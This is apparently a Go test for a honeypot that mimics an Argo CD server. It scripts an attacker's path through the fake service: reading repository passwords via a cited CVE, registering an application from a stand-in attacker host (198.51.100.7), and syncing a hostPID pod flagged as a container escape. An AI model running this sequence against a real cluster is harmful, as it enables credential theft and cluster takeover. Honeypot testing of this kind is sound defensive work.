package cloud

import (
	"fmt"
	"net/http"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
)

// Somebody with a token reads the repositories' passwords (CVE-2025-55190), and deploys a manifest of their own, which
// then runs in the cluster that the other services show.
func TestArgoCD(t *testing.T) {
	c := webtest.New(t, "argocd")
	c.JSON(401, "GET", "/api/v1/projects/default/detailed", "")
	in := func(pass string) string { return `{"username":"admin","password":"` + pass + `"}` }
	token := "Authorization: Bearer " + c.JSON(200, "POST", "/api/v1/session", in("first")).(map[string]any)["token"].(string)
	if _, b := c.Do("POST", "/api/v1/session", in("second")); b != `{"error":"Invalid username or password","code":16,"message":"Invalid username or password"}` {
		t.Errorf("a second password: %s", b)
	}
	has(t, "version", fmt.Sprint(c.JSON(200, "GET", "/api/version", "", token)), "v3.1.1+fa342d1")
	has(t, "projects", fmt.Sprint(c.JSON(200, "GET", "/api/v1/projects", "", token)), "default")
	has(t, "a project", fmt.Sprint(c.JSON(200, "GET", "/api/v1/projects/default/detailed", "", token)), world.Bait(c.Deps.Machine).GitLab, "repositories")
	lacks(t, "the plain list", fmt.Sprint(c.JSON(200, "GET", "/api/v1/repositories", "", token)), "password")
	has(t, "a missing one", fmt.Sprint(c.JSON(403, "GET", "/api/v1/applications/none", "", token)), "permission denied")

	c.JSON(200, "POST", "/api/v1/applications", `{"metadata":{"name":"evil"},"spec":{"project":"default","source":{"repoURL":"https://198.51.100.7/x.git","path":"."},"destination":{"server":"https://kubernetes.default.svc","namespace":"default"}}}`, token)
	has(t, "its status", fmt.Sprint(c.JSON(200, "GET", "/api/v1/applications/evil", "", token)), "ComparisonError", "198.51.100.7")
	pod := `{\"apiVersion\":\"v1\",\"kind\":\"Pod\",\"metadata\":{\"name\":\"evil\"},\"spec\":{\"hostPID\":true,\"containers\":[{\"name\":\"a\",\"image\":\"alpine\",\"command\":[\"id\"]}]}}`
	c.JSON(200, "POST", "/api/v1/applications/evil/sync", `{"manifests":["`+pod+`"]}`, token)
	if e, ok := c.Find(containerRun); !ok || e.Command != "id" || e.Data["escape"] != true {
		t.Errorf("no record of the pod: %v", c.Events)
	}
	has(t, "the tree", fmt.Sprint(c.JSON(200, "GET", "/api/v1/applications/evil/resource-tree", "", token)), "Pod", "evil")
	has(t, "the manifests", fmt.Sprint(c.JSON(200, "GET", "/api/v1/applications/evil/manifests", "", token)), "alpine")
	has(t, "the cluster", webtest.With(t, "kube-apiserver", c.Deps).Raw("GET /api/v1/namespaces/default/pods HTTP/1.1\r\nHost: a\r\nAuthorization: Bearer a\r\nConnection: close\r\n\r\n"), `"name":"evil"`)
	c.JSON(200, "DELETE", "/api/v1/applications/evil", "", token)
	lacks(t, "the list", fmt.Sprint(c.JSON(200, "GET", "/api/v1/applications", "", token)), "evil")

	if res, b := c.Do("GET", "/nothing.js", "", "Accept: */*"); res.StatusCode != http.StatusNotFound || b != "404 page not found\n" {
		t.Errorf("a missing file: %d %.60s", res.StatusCode, b)
	}
	if res, b := c.Do("GET", "/applications", "", "Accept: text/html"); res.StatusCode != http.StatusOK || !strings.Contains(b, "<title>Argo CD</title>") {
		t.Errorf("a page: %d %.60s", res.StatusCode, b)
	}
}
